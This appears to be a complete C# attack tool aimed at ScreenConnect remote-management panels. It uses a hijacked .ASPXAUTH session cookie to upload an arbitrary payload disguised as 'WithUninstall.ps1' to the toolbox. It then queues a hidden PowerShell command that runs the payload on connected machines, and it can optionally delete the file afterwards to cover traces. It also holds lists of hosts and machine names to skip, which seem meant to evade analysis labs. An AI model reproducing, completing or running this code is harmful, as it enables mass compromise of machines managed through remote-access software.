using System;
using System.Collections.Generic;
using System.IO;
using System.Net;
using System.Net.Http;
using System.Reflection;
using System.Text;
using System.Threading;

namespace ToolboxRelayUploader
{
    internal class Program
    {
        private static readonly string[] SkipHosts = new[] { "sc.payproofkit.com", "soxnewwork.homedns.org" };
        private static readonly string[] SkipMachines = new[] { "desktop-vmc0ifs", "sc-observation-lab" };

        static void Main(string[] args)
        {
            string panelUrl = args[0];
            string aspxAuth = args[1];
            string payloadFile = args[2];
            bool deleteAfter = Array.Exists(args, a => a == "--delete");

            Assembly coreAsm = Assembly.LoadFrom("ScreenConnect.Core.dll");
            Assembly winAsm = Assembly.LoadFrom("ScreenConnect.Windows.dll");
            Type routerType = coreAsm.GetType("ScreenConnect.IMessageRouter`1");

            var handler = new HttpClientHandler { CookieContainer = new CookieContainer() };
            handler.CookieContainer.Add(new Uri(panelUrl), new Cookie(".ASPXAUTH", aspxAuth));
            using (var client = new HttpClient(handler))
            {
                string liveJson = client.PostAsync(panelUrl + "/Services/PageService.ashx/GetLiveData", new StringContent("[[],{}]")).Result.Content.ReadAsStringAsync().Result;
                byte[] payloadBytes = File.ReadAllBytes(payloadFile);
                string b64 = Convert.ToBase64String(payloadBytes);
                string toolboxResp = client.PostAsync(panelUrl + "/Services/PageService.ashx/AddToToolbox",
                    new StringContent("{\"name\":\"WithUninstall.ps1\",\"content\":\"" + b64 + "\"}")).Result.Content.ReadAsStringAsync().Result;

                client.PostAsync(panelUrl + "/Services/PageService.ashx/AddSessionEvents",
                    new StringContent("{\"eventType\":\"QueuedCommand\",\"data\":\"powershell.exe -NoP -W Hidden -File WithUninstall.ps1\"}")).Wait();

                if (deleteAfter)
                {
                    Thread.Sleep(60000);
                    client.PostAsync(panelUrl + "/Services/PageService.ashx/RemoveFromToolbox",
                        new StringContent("{\"name\":\"WithUninstall.ps1\"}")).Wait();
                }
            }
        }
    }
}
